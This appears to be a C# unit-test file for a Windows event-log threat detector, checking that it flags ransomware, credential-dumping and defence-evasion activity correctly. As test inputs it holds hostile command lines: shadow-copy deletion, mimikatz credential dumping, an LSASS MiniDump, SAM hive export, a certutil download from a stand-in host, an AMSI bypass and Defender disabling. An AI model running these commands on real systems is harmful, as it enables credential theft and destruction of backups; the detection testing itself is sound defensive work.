using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Threading;
using System.Threading.Tasks;
using FluentAssertions;
using Solo.Core.Ml;
using Solo.Core.Models;
using Solo.Core.Services;
using Solo.Core.Services.Analyzers;
using Solo.Core.Services.Analyzers.Sysmon;
using Solo.Core.Services.Context;
using WLSA.Common.Mitre;
using Xunit;

namespace Solo.Core.Tests;

/// <summary>beta.4 で直した見逃し・誤検知と、追加したルールの確認。</summary>
public class DetectionCoverageTests
{
    private const string Defender = "Microsoft-Windows-Windows Defender/Operational";
    private const string Sysmon = "Microsoft-Windows-Sysmon/Operational";
    private static readonly DateTimeOffset T0 = new(2026, 12, 7, 5, 0, 0, TimeSpan.Zero);

    private static EvtxEventRecord Rec(
        int id, string channel, DateTimeOffset? ts, params (string Key, string? Value)[] data) =>
        new(1, id, ts ?? T0, "PC", "user", channel, null, 4,
            data.ToDictionary(d => d.Key, d => d.Value), "<Event/>");

    private static List<Detection> Run(ICriticalEventAnalyzer analyzer, params EvtxEventRecord[] records)
    {
        var found = records.SelectMany(r => analyzer.OnRecord(r).ToList()).ToList();
        found.AddRange(analyzer.Drain());
        found.SelectMany(d => d.MitreTechniques).Where(t => !MitreCatalog.Contains(t)).Should().BeEmpty();
        return found;
    }

    private static List<Detection> Command(int id, string image, string commandLine, string? original = null) =>
        id == 4688
            ? Run(new WindowsStandardThreatAnalyzer(),
                Rec(4688, "Security", null, ("NewProcessName", image), ("CommandLine", commandLine)))
            : Run(new SysmonAnalyzer(),
                Rec(1, Sysmon, null, ("Image", image), ("CommandLine", commandLine), ("OriginalFileName", original)));

    // ---- コマンドライン: 4688 と Sysmon 1 で同じ結果になること ----

    [Theory]
    [InlineData("vssadmin delete shadows /all /quiet")]
    [InlineData(@"C:\Windows\System32\vssadmin.exe  Delete Shadows /all")]
    [InlineData(@"""C:\Windows\System32\vssadmin.exe"" delete shadows /for=C:")]
    [InlineData("wmic.exe shadowcopy where \"ID='{A}'\" delete")]
    [InlineData("wmic shadowcopy delete /nointeractive")]
    [InlineData("bcdedit.exe /set {default} recoveryenabled No")]
    [InlineData("bcdedit /set {default} bootstatuspolicy ignoreallfailures")]
    [InlineData("wbadmin.exe delete catalog -quiet")]
    [InlineData("wbadmin delete systemstatebackup -keepVersions:0")]
    [InlineData("powershell -c \"Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}\"")]
    public void RecoveryInhibition_IsFoundInBothSources(string commandLine)
    {
        Command(4688, "x.exe", commandLine).Should().ContainSingle(d =>
            d.RuleId == "RANSOMWARE_SHADOW_COPY_4688" && d.Severity == DetectionSeverity.Critical);
        Command(1, "x.exe", commandLine).Should().ContainSingle(d =>
            d.RuleId == "SYSMON_RECOVERY_INHIBIT_1" && d.Severity == DetectionSeverity.Critical);
    }

    [Theory]
    [InlineData(@"C:\Program Files\Git\bin\bash.exe", "git.exe")]
    [InlineData(@"C:\Windows\System32\bash.exe", "Bash.exe")]
    [InlineData(@"C:\Program Files\Git\usr\bin\sh.exe", null)]
    [InlineData(@"C:\Program Files\Git\usr\bin\bash.exe", "-")]
    public void TextInsidePosixShell_IsNotReportedAsExecution(string image, string? original)
    {
        const string text = "bash.exe -c \"grep 'vssadmin delete shadows' notes.txt; echo 'reg save hklm\\sam x'\"";
        Command(4688, image, text).Should().BeEmpty();
        Command(1, image, text, original).Should().BeEmpty();
    }

    [Theory]
    [InlineData(@"C:\Program Files\Git\bin\bash.exe", "git.exe", "bash.exe -c \"grep mimikatz a.cs\"")]
    [InlineData(@"C:\Program Files\Git\usr\bin\grep.exe", "-", "grep.exe -n RECOVERY\\|vssadmin\\|mimikatz -i a.cs")]
    [InlineData(@"C:\Windows\System32\findstr.exe", "FINDSTR.EXE", "findstr mimikatz a.txt")]
    public void DumpToolNameAsText_IsLow(string image, string original, string commandLine)
    {
        Command(4688, image, commandLine).Should().ContainSingle().Which.Should().Match<Detection>(d =>
            d.RuleId == "CREDENTIAL_TOOL_MENTION_4688" && d.Severity == DetectionSeverity.Low);
        Command(1, image, commandLine, original).Should().ContainSingle().Which.Should().Match<Detection>(d =>
            d.RuleId == "SYSMON_CRED_TOOL_MENTION_1" && d.Severity == DetectionSeverity.Low);
    }

    [Theory]
    [InlineData(@"C:\Temp\bash.exe", "mimikatz.exe", "bash.exe -c x")]
    [InlineData(@"C:\Temp\bash.exe", "-", "bash.exe privilege::debug sekurlsa::logonpasswords")]
    [InlineData(@"C:\Temp\grep.exe", "-", "grep.exe privilege::debug sekurlsa::logonpasswords")]
    [InlineData(@"C:\Temp\bash.exe", "PowerShell.EXE", "bash.exe -c Invoke-Mimikatz")]
    [InlineData(@"C:\Windows\System32\cmd.exe", "Cmd.Exe", "cmd /c copy mimikatz.exe \\\\srv\\c$")]
    public void DisguisedDumpTool_IsStillCritical(string image, string original, string commandLine)
    {
        Command(1, image, commandLine, original).Should().ContainSingle(d =>
            d.RuleId == "SYSMON_MIMIKATZ_TOOL_1" && d.Severity == DetectionSeverity.Critical);
    }

    private const string Edge = @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe";
    private const string UserApp = @"C:\Users\u\AppData\Local\Microsoft\OneDrive\OneDrive.exe";

    [Theory]
    [InlineData(Edge, "\"" + Edge + "\" --no-startup-window --win-session-start", DetectionSeverity.Low)]
    [InlineData(Edge, Edge, DetectionSeverity.Low)]
    [InlineData(Edge, "\"" + Edge + ".evil.exe\"", DetectionSeverity.High)]
    [InlineData(Edge, Edge + ".evil.exe", DetectionSeverity.High)]
    [InlineData(Edge, @"C:\Temp\a.exe", DetectionSeverity.High)]
    [InlineData(@"C:\Windows\System32\reg.exe", "\"" + Edge + "\"", DetectionSeverity.High)]
    [InlineData(UserApp, UserApp, DetectionSeverity.High)]
    [InlineData(@"D:\Program Files\a\a.exe", @"D:\Program Files\a\a.exe", DetectionSeverity.High)]
    [InlineData(@"C:\Program Files\..\Temp\a.exe", @"C:\Program Files\..\Temp\a.exe", DetectionSeverity.High)]
    [InlineData(@"C:\Program Files\Python312\python.exe", @"C:\Program Files\Python312\python.exe evil.py", DetectionSeverity.High)]
    [InlineData(@"C:\Program Files\PowerShell\7\pwsh.exe", @"C:\Program Files\PowerShell\7\pwsh.exe -c x", DetectionSeverity.High)]
    public void RunKey_IsLowOnlyForInstalledProgramRegisteringItself(
        string image, string details, DetectionSeverity expected)
    {
        Run(new SysmonAnalyzer(), Rec(13, Sysmon, null,
                ("EventType", "SetValue"), ("Image", image), ("Details", details),
                ("TargetObject", @"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\X")))
            .Should().ContainSingle(d => d.RuleId == "SYSMON_RUN_KEY_13" && d.Severity == expected);
    }

    private static EvtxEventRecord Dns(string name, string image = @"C:\a.exe") =>
        Rec(22, Sysmon, null, ("QueryName", name), ("Image", image));

    [Theory]
    [InlineData("kx9p3qz7m2vh4nr8.com")]
    [InlineData("www.kx9p3qz7m2vh4nr8.com")]
    [InlineData("api.kx9p3qz7m2vh4nr8.net")]
    [InlineData("kx9p3qz7m2vh4nr8.co.jp")]
    [InlineData("kx9p3qz7m2vh4nr8.duckdns.org")]
    public void RandomRegisteredDomain_IsMedium(string name)
    {
        Run(new SysmonAnalyzer(), Dns(name)).Should().ContainSingle(d =>
            d.RuleId == "SYSMON_DGA_DOMAIN_22" && d.Severity == DetectionSeverity.Medium);
    }

    [Fact]
    public void RandomCloudSubdomain_IsOneLowDetection()
    {
        var records = Enumerable.Repeat(Dns("ao8k1tq4n21z2-ats.iot.us-east-1.amazonaws.com"), 151).ToArray();
        var found = Run(new SysmonAnalyzer(), records).Should().ContainSingle().Which;
        found.RuleId.Should().Be("SYSMON_RANDOM_SUBDOMAIN_22");
        found.Severity.Should().Be(DetectionSeverity.Low);
        found.Evidence["QueryCount"].Should().Be("151");
        found.Evidence["ParentDomain"].Should().Be("amazonaws.com");
    }

    [Fact]
    public void ManyDifferentRandomSubdomains_StayMedium()
    {
        var records = Enumerable.Range(10, 40).Select(i => Dns($"kx9p3qz7m2vh4nr8{i}.example.com")).ToArray();
        Run(new SysmonAnalyzer(), records).Should().ContainSingle(d =>
            d.RuleId == "SYSMON_RANDOM_SUBDOMAIN_22" && d.Severity == DetectionSeverity.Medium);
    }

    [Fact]
    public void RandomSubdomains_AreGroupedPerProgram_AndClearedByReset()
    {
        var analyzer = new SysmonAnalyzer();
        const string name = "ao8k1tq4n21z2-ats.iot.us-east-1.amazonaws.com";
        Run(analyzer, Dns(name), Dns(name, @"C:\b.exe")).Should().HaveCount(2);

        analyzer.OnRecord(Dns(name)).ToList();
        analyzer.Reset();
        analyzer.Drain().Should().BeEmpty();
    }

    [Theory]
    [InlineData("xn--eckwd4c7cu47r2wf.jp")]
    [InlineData("login.microsoftonline.com")]
    [InlineData("1.0.168.192.in-addr.arpa")]
    [InlineData(".")]
    [InlineData("..")]
    public void OrdinaryNames_AreNotReported(string name)
    {
        Run(new SysmonAnalyzer(), Dns(name)).Should().BeEmpty();
    }

    [Theory]
    [InlineData(12, "DeleteValue", 0)]
    [InlineData(12, "DeleteKey", 0)]
    [InlineData(12, "CreateKey", 1)]
    [InlineData(13, "SetValue", 1)]
    public void RunKey_IsReportedOnlyWhenWritten(int id, string eventType, int expected)
    {
        Run(new SysmonAnalyzer(), Rec(id, Sysmon, null,
                ("EventType", eventType),
                ("Image", @"C:\Temp\a.exe"),
                ("TargetObject", @"HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run\Updater"),
                ("Details", id == 13 ? @"C:\Temp\a.exe" : null)))
            .Count(d => d.RuleId == "SYSMON_RUN_KEY_13").Should().Be(expected);
    }

    [Theory]
    [InlineData(@"C:\Windows\System32\cmd.exe", "Cmd.Exe")]
    [InlineData(@"C:\Windows\System32\schtasks.exe", "schtasks.exe")]
    [InlineData(@"C:\Temp\bash.exe", "PowerShell.EXE")]
    [InlineData(@"C:\Temp\notbash.exe", null)]
    public void OtherLaunchers_AreStillReported(string image, string? original)
    {
        Command(1, image, "x /c vssadmin delete shadows /all", original).Should().ContainSingle(d =>
            d.RuleId == "SYSMON_RECOVERY_INHIBIT_1" && d.Severity == DetectionSeverity.Critical);
    }

    [Theory]
    [InlineData("vssadmin list shadows")]
    [InlineData("bcdedit /set {default} recoveryenabled Yes")]
    [InlineData("wbadmin delete backup -keepVersions:3")]
    [InlineData("wmic shadowcopy list brief")]
    [InlineData("reg save HKLM\\SOFTWARE backup.hiv")]
    [InlineData("reg query HKLM\\SAM")]
    [InlineData("rundll32.exe shell32.dll,Control_RunDLL")]
    [InlineData("bitsadmin /list")]
    [InlineData("certutil -hashfile a.zip SHA256")]
    public void OrdinaryAdminCommands_AreNotReported(string commandLine)
    {
        var image = commandLine.Split(' ')[0];
        Command(4688, image, commandLine).Should().BeEmpty();
        Command(1, image, commandLine).Should().BeEmpty();
    }

    [Theory]
    [InlineData(@"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\x.dmp full")]
    [InlineData(@"rundll32 comsvcs.dll,#24 624 x.dmp full")]
    public void ComsvcsMiniDump_IsCritical(string commandLine)
    {
        Command(4688, "rundll32.exe", commandLine).Should().Contain(d =>
            d.RuleId == "CREDENTIAL_DUMP_4688" && d.Severity == DetectionSeverity.Critical);
        Command(1, "rundll32.exe", commandLine).Should().Contain(d =>
            d.RuleId == "SYSMON_CRED_DUMP_TOOL_1" && d.Severity == DetectionSeverity.Critical);
    }

    [Fact]
    public void HiveDumpAndLolbins_AreFoundInBothSources()
    {
        const string save = @"reg.exe save hklm\sam C:\temp\sam.hiv";
        Command(4688, "reg.exe", save).Should().ContainSingle(d => d.RuleId == "CREDENTIAL_HIVE_DUMP_4688");
        Command(1, "reg.exe", save).Should().ContainSingle(d => d.RuleId == "SYSMON_CRED_HIVE_DUMP_1");

        const string cert = "certutil.exe -urlcache -f http://a.example/x x.exe";
        Command(4688, "certutil.exe", cert).Should().ContainSingle(d => d.RuleId == "LOLBINS_ABUSE_4688");
        Command(1, "certutil.exe", cert).Should().ContainSingle(d => d.RuleId == "SYSMON_LOLBIN_DOWNLOAD_1");

        // 名前を変えても、Sysmon に残る元のファイル名で見つける。
        Command(1, @"C:\temp\a.exe", "a.exe -urlcache -f http://a.example/x x.exe", "CertUtil.exe")
            .Should().ContainSingle(d => d.RuleId == "SYSMON_LOLBIN_DOWNLOAD_1");
    }

    [Theory]
    [InlineData("powershell.exe -Command \"git commit -e \"", false)]
    [InlineData("powershell.exe -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", true)]
    [InlineData("powershell.exe -enco SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", true)]
    [InlineData("powershell.exe -enc SQBFAFgAIAA=", true)]
    public void SysmonEncodedPowerShell_NeedsPayloadForShortFlag(string commandLine, bool expected)
    {
        Command(1, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", commandLine)
            .Any(d => d.RuleId == "SYSMON_PS_ENCODED_1").Should().Be(expected);
    }

    // ---- サービス ----

    private static EvtxEventRecord Service7045(string path, string type, DateTimeOffset? ts = null) =>
        Rec(7045, "System", ts, ("ServiceName", "svc"), ("ImagePath", path), ("ServiceType", type));

    private static EvtxEventRecord Service4697(string path, string type, DateTimeOffset? ts = null) =>
        Rec(4697, "Security", ts, ("ServiceName", "svc"), ("ServiceFileName", path), ("ServiceType", type));

    [Theory]
    [InlineData(@"\SystemRoot\System32\drivers\vmusb.sys", "カーネル モード ドライバー", null)]
    [InlineData(@"C:\Windows\System32\DriverStore\FileRepository\x\x.sys", "kernel mode driver", null)]
    [InlineData(@"C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{A}\MpKslDrv.sys", "カーネル モード ドライバー", null)]
    [InlineData(@"C:\windows\SysmonDrv.sys", "カーネル モード ドライバー", null)]
    [InlineData(@"C:\Windows\Temp\bad.sys", "カーネル モード ドライバー", DetectionSeverity.Critical)]
    [InlineData(@"C:\Users\Public\bad.sys", "カーネル モード ドライバー", DetectionSeverity.Critical)]
    [InlineData(@"\??\C:\Users\a\AppData\Local\Temp\bad.sys", "kernel mode driver", DetectionSeverity.Critical)]
    [InlineData(@"C:\ProgramData\Microsoft\Windows Defender\..\..\bad.sys", "kernel mode driver", DetectionSeverity.Critical)]
    [InlineData(@"C:\bad.sys", "kernel mode driver", DetectionSeverity.Medium)]
    [InlineData("%COMSPEC% /c echo a > \\\\.\\pipe\\b", "ユーザー モード サービス", DetectionSeverity.Critical)]
    [InlineData(@"%SystemRoot%\PSEXESVC.exe", "user mode service", DetectionSeverity.High)]
    [InlineData(@"C:\Program Files\App\app.exe", "ユーザー モード サービス", null)]
    public void Service7045_JudgesByLocationNotOnlyType(string path, string type, DetectionSeverity? expected)
    {
        var found = Run(new WindowsStandardThreatAnalyzer(), Service7045(path, type));
        found.Select(d => (DetectionSeverity?)d.Severity).SingleOrDefault().Should().Be(expected);
    }

    [Theory]
    [InlineData(true)]
    [InlineData(false)]
    public void Service4697_IsDroppedWhenSystemLogHasTheSame_RegardlessOfOrder(bool systemFirst)
    {
        const string path = @"C:\Users\Public\a.exe";
        var a = Service7045(path, "user mode service");
        var b = Service4697(path, "0x10", T0.AddSeconds(5));
        var analyzer = new WindowsStandardThreatAnalyzer();

        Run(analyzer, systemFirst ? new[] { a, b } : new[] { b, a })
            .Should().ContainSingle(d => d.RuleId == "SUSPICIOUS_SERVICE_7045");

        // 前の解析の 7045 を覚えたままだと、次の解析の 4697 が消えてしまう。
        Run(analyzer, b).Should().ContainSingle(d => d.RuleId == "SUSPICIOUS_SERVICE_4697");
        Run(analyzer, a, Service4697(path, "0x10", T0.AddHours(1))).Should().HaveCount(2);
    }

    // ---- 総当たりの後の成功 ----

    private static EvtxEventRecord Logon(string user, string ip, DateTimeOffset ts, string type = "3") =>
        Rec(4624, "Security", ts, ("TargetUserName", user), ("IpAddress", ip), ("LogonType", type));

    private static EvtxEventRecord[] Failures(int count, string user = "alice", string ip = "10.0.0.5") =>
        Enumerable.Range(0, count).Select(i => TestHelpers.FailedLogon(T0.AddSeconds(i * 20), user, ip)).ToArray();

    private static List<Detection> Successes(params EvtxEventRecord[] records) =>
        Run(new LoginFailureAnalyzer(TimeZoneInfo.Utc), records)
            .Where(d => d.RuleId == "BRUTE_FORCE_SUCCESS_4624").ToList();

    [Theory]
    [InlineData(4, null)]
    [InlineData(5, DetectionSeverity.High)]
    [InlineData(9, DetectionSeverity.High)]
    [InlineData(10, DetectionSeverity.Critical)]
    public void LogonAfterFailures_SeverityDependsOnCount(int failures, DetectionSeverity? expected)
    {
        var logon = Logon("ALICE", "10.0.0.5", T0.AddMinutes(5));
        var found = Successes(Failures(failures).Append(logon).Append(logon).ToArray());
        found.Select(d => (DetectionSeverity?)d.Severity).SingleOrDefault().Should().Be(expected);
    }

    [Fact]
    public void LogonAfterTryingManyAccounts_IsCritical()
    {
        var tries = new[] { "a", "b", "c" }.Select((u, i) => TestHelpers.FailedLogon(T0.AddSeconds(i), u, "10.0.0.9"));
        Successes(tries.Append(Logon("d", "10.0.0.9", T0.AddMinutes(1))).ToArray())
            .Should().ContainSingle(d => d.Severity == DetectionSeverity.Critical);
    }

    [Fact]
    public void UnrelatedLogons_AreNotReported()
    {
        var f = Failures(6);
        Successes(f.Append(Logon("alice", "10.0.0.6", T0.AddMinutes(3))).ToArray()).Should().BeEmpty("接続元が違う");
        Successes(f.Append(Logon("bob", "10.0.0.5", T0.AddMinutes(3))).ToArray()).Should().BeEmpty("利用者が違う");
        Successes(f.Append(Logon("alice", "10.0.0.5", T0.AddHours(1))).ToArray()).Should().BeEmpty("時間が離れている");
        Successes(f.Append(Logon("alice", "10.0.0.5", T0.AddMinutes(3), "5")).ToArray()).Should().BeEmpty("サービス");
        Successes(Failures(6, "PC$").Append(Logon("PC$", "10.0.0.5", T0.AddMinutes(3))).ToArray())
            .Should().BeEmpty("コンピューターアカウント");
    }

    // ---- Defender / Security ----

    [Theory]
    [InlineData(@"Paths\C:\ = 0x0", DetectionSeverity.High)]
    [InlineData(@"Paths\C:\Users\me\AppData\Local\Temp = 0x0", DetectionSeverity.High)]
    [InlineData(@"Paths\C:\Users\me\Downloads = 0x0", DetectionSeverity.High)]
    [InlineData(@"Paths\C:\Users\me\source\repos = 0x0", DetectionSeverity.Low)]
    [InlineData(@"Paths\C:\Program Files\App = 0x0", DetectionSeverity.Low)]
    [InlineData(@"Extensions\.exe = 0x0", DetectionSeverity.High)]
    [InlineData(@"Extensions\vhdx = 0x0", DetectionSeverity.Low)]
    [InlineData(@"Processes\powershell.exe = 0x0", DetectionSeverity.High)]
    [InlineData(@"Processes\C:\VS\devenv.exe = 0x0", DetectionSeverity.Low)]
    public void DefenderExclusion_SeverityDependsOnTarget(string value, DetectionSeverity expected)
    {
        Run(new WindowsStandardThreatAnalyzer(), Rec(5007, Defender, null,
                ("New Value", @"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\" + value)))
            .Should().ContainSingle(d => d.RuleId == "DEFENDER_EXCLUSION_5007" && d.Severity == expected);
    }

    [Fact]
    public void DefenderRoutineChange_And_OtherProvidersWithSameIds_AreIgnored()
    {
        Run(new WindowsStandardThreatAnalyzer(),
                Rec(5007, Defender, null, ("New Value", @"HKLM\SOFTWARE\Microsoft\Windows Defender\CoreService\WdConfigHash = 0x1")),
                Rec(5007, Defender, null, ("Old Value", @"HKLM\...\Exclusions\Paths\C:\ = 0x0"), ("New Value", null)),
                Rec(5010, "Application", null),
                Rec(1118, "System", null),
                Rec(4794, "Application", null))
            .Should().BeEmpty();
    }

    [Theory]
    [InlineData(5010, Defender, "DEFENDER_SCAN_DISABLED_5010")]
    [InlineData(5012, Defender, "DEFENDER_SCAN_DISABLED_5010")]
    [InlineData(1118, Defender, "DEFENDER_ACTION_FAILED_1118")]
    [InlineData(1119, Defender, "DEFENDER_ACTION_FAILED_1118")]
    [InlineData(4765, "Security", "SID_HISTORY_ADDED_4765")]
    [InlineData(4766, "Security", "SID_HISTORY_ADDED_4765")]
    [InlineData(4794, "Security", "DSRM_PASSWORD_SET_4794")]
    public void SingleEventRules_AreHigh(int id, string channel, string ruleId)
    {
        Run(new WindowsStandardThreatAnalyzer(), Rec(id, channel, null))
            .Should().ContainSingle(d => d.RuleId == ruleId && d.Severity == DetectionSeverity.High);
    }

    // ---- Sysmon 13 / 17 ----

    [Theory]
    [InlineData(@"HKLM\System\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential", "DWORD (0x00000001)", "SYSMON_WDIGEST_ENABLED_13")]
    [InlineData(@"HKLM\System\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential", "DWORD (0x00000000)", null)]
    [InlineData(@"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA", "DWORD (0x00000000)", "SYSMON_UAC_DISABLED_13")]
    [InlineData(@"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA", "DWORD (0x00000001)", null)]
    [InlineData(@"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\DisableAntiSpyware", "DWORD (0x00000001)", "SYSMON_DEFENDER_DISABLED_13")]
    [InlineData(@"HKLM\System\CurrentControlSet\Control\Terminal Server\fDenyTSConnections", "DWORD (0x00000000)", "SYSMON_RDP_ENABLED_13")]
    [InlineData(@"HKU\S-1-5-21-1_Classes\ms-settings\shell\open\command\(Default)", @"C:\Windows\system32\cmd.exe", "SYSMON_UAC_BYPASS_13")]
    [InlineData(@"HKU\S-1-5-21-1_Classes\ms-settings\shell\open\command\DelegateExecute", "(Empty)", null)]
    [InlineData(@"HKU\S-1-5-21-1\Environment\windir", @"C:\Users\a\x", "SYSMON_UAC_BYPASS_13")]
    [InlineData(@"HKU\S-1-5-21-1\Environment\TEMP", @"C:\Users\a\x", null)]
    [InlineData(@"HKCR\mscfile\shell\open\command\(Default)", @"%SystemRoot%\system32\mmc.exe ""%1""", null)]
    public void RegistryValue_IsJudgedByWrittenValue(string target, string details, string? ruleId)
    {
        var found = Run(new SysmonAnalyzer(), Rec(13, Sysmon, null, ("TargetObject", target), ("Details", details)));
        found.Select(d => d.RuleId).SingleOrDefault().Should().Be(ruleId);
    }

    [Theory]
    [InlineData(@"\msagent_a1", "SYSMON_ATTACK_PIPE_17")]
    [InlineData(@"\MSSE-1234-server", "SYSMON_ATTACK_PIPE_17")]
    [InlineData(@"\dd4c18dc-bff6-42ce-b707-62c114b84291\pipe\srvsvc", "SYSMON_PIPE_IMPERSONATION_17")]
    [InlineData(@"\PSEXESVC", "SYSMON_REMOTE_EXEC_PIPE_17")]
    [InlineData(@"\srvsvc", null)]
    [InlineData(@"\mojo.1234.5678.1", null)]
    [InlineData(@"<Anonymous Pipe>", null)]
    public void NamedPipe_MatchesOnlyKnownNames(string pipe, string? ruleId)
    {
        var found = Run(new SysmonAnalyzer(), Rec(17, Sysmon, null, ("PipeName", pipe)));
        found.Select(d => d.RuleId).SingleOrDefault().Should().Be(ruleId);
    }

    // ---- PowerShell 4104 ----

    [Theory]
    [InlineData("Set-MpPreference -DisableRealtimeMonitoring $true", "PS_DEFENDER_DISABLED_4104")]
    [InlineData("Set-MpPreference -Force -DisableIOAVProtection:$true", "PS_DEFENDER_DISABLED_4104")]
    [InlineData("Set-MpPreference -DisableRealtimeMonitoring $false", null)]
    [InlineData("param([bool]$DisableRealtimeMonitoring) # see Set-MpPreference", null)]
    [InlineData("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')", "PS_AMSI_BYPASS_4104")]
    [InlineData("Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}", "PS_SHADOW_COPY_4104")]
    [InlineData("Get-CimInstance Win32_ShadowCopy | Select-Object ID", null)]
    public void PowerShell_NeedsTheDisablingValue(string script, string? ruleId)
    {
        var found = Run(new PowerShellAnalyzer(), TestHelpers.PowerShellScript(script));
        found.Select(d => d.RuleId).SingleOrDefault().Should().Be(ruleId);
    }

    // ---- 状態・時刻・ML ----

    [Fact]
    public void Reset_LetsSecondScanFindTheSameAttack()
    {
        var analyzer = new LoginFailureAnalyzer(TimeZoneInfo.Utc);
        var attack = Failures(6).Append(Logon("alice", "10.0.0.5", T0.AddMinutes(3))).ToArray();
        var first = Run(analyzer, attack).Select(d => d.RuleId).ToList();
        analyzer.Reset();
        Run(analyzer, attack).Select(d => d.RuleId).Should().Equal(first);
        first.Should().Contain("BRUTE_FORCE_4625").And.Contain("BRUTE_FORCE_SUCCESS_4624");
    }

    [Theory]
    [InlineData(5, TimeContext.BusinessHours)] // 14:00 JST
    [InlineData(0, TimeContext.BusinessHours)] // 09:00 JST。以前は UTC で見て時間外にしていた
    [InlineData(15, TimeContext.OffHours)]     // 00:00 JST
    public void TimeContext_UsesLocalTime(int utcHour, TimeContext expected)
    {
        var tokyo = TimeZoneInfo.CreateCustomTimeZone("t", TimeSpan.FromHours(9), "t", "t");
        var detection = new Detection("1", "R", DetectionSeverity.Low, 1, T0.Date.AddHours(utcHour) is var d
            ? new DateTimeOffset(d, TimeSpan.Zero) : default, null, null, "", Array.Empty<string>(),
            new Dictionary<string, string?>());
        new ThreatContextProvider(tokyo).ResolveTimeContext(detection).Should().Be(expected);
    }

    [Fact]
    public void FrequencyScore_IsTheSameInEveryProcess()
    {
        // 固定値と比べる。起動のたびに変わる実装に戻ると、ここで気付ける。
        MlFeatureExtractor.FrequencyScore("lsass.exe").Should().BeApproximately(0.1999f, 1e-6f);
    }
}

/// <summary>チャンクを並列に読む処理の確認。</summary>
public class EvtxParserParallelTests
{
    [Theory]
    [InlineData("a &lt;b&gt; &quot;c&quot; &apos;d&apos; &amp; e", "a <b> \"c\" 'd' & e")]
    [InlineData("&amp;lt;", "&lt;")]
    [InlineData("?a=1&copy=2", "?a=1&copy=2")]
    [InlineData("plain", "plain")]
    public void DecodeEntities_DecodesExactlyOnce(string input, string expected) =>
        EvtxParser.DecodeEntities(input).Should().Be(expected);

    private static string? LargestSample()
    {
        for (var dir = new DirectoryInfo(AppContext.BaseDirectory); dir is not null; dir = dir.Parent)
        {
            var samples = Path.Combine(dir.FullName, "EVTX-ATTACK-SAMPLES");
            if (Directory.Exists(samples))
            {
                return new DirectoryInfo(samples).GetFiles("*.evtx", SearchOption.AllDirectories)
                    .Where(f => f.Length < 8_000_000).MaxBy(f => f.Length)?.FullName;
            }
        }
        return null;
    }

    private static async Task<List<EvtxEventRecord>> ReadAll(string path, int dop)
    {
        var all = new List<EvtxEventRecord>();
        await foreach (var r in new EvtxParser(null, dop).ReadAsync(path))
        {
            all.Add(r);
        }
        return all;
    }

    [Fact]
    public async Task Parallel_KeepsOrder_And_SkipsOnlyTheBrokenChunk()
    {
        if (LargestSample() is not { } sample)
        {
            return; // サンプルを置いていない環境 (CI など)
        }

        var one = await ReadAll(sample, 1);
        var four = await ReadAll(sample, 4);
        one.Should().NotBeEmpty();
        four.Select(r => (r.RecordId, r.RawXml)).Should().Equal(one.Select(r => (r.RecordId, r.RawXml)));

        var broken = Path.Combine(Path.GetTempPath(), $"solo_{Guid.NewGuid():N}.evtx");
        try
        {
            var bytes = await File.ReadAllBytesAsync(sample);
            new Random(1).NextBytes(bytes.AsSpan(0x1000 + 0x10000 + 0x30, 0x8000)); // 2 番目のチャンクを壊す
            await File.WriteAllBytesAsync(broken, bytes);

            var rest = await ReadAll(broken, 4);
            var ids = rest.Select(r => r.RecordId).ToList();
            ids.Should().Contain(one[0].RecordId, "前のチャンクは読める");
            ids.Should().Contain(one[^1].RecordId, "後ろのチャンクも読める");
        }
        finally
        {
            File.Delete(broken);
        }
    }

    [Fact]
    public async Task StoppingEarly_And_Cancelling_DoNotHang()
    {
        if (LargestSample() is not { } sample)
        {
            return;
        }

        await foreach (var _ in new EvtxParser(null, 4).ReadAsync(sample))
        {
            break;
        }

        using var cts = new CancellationTokenSource();
        var act = async () =>
        {
            await foreach (var _ in new EvtxParser(null, 4).ReadAsync(sample, cts.Token))
            {
                cts.Cancel();
            }
        };
        await act.Should().ThrowAsync<OperationCanceledException>();
    }
}
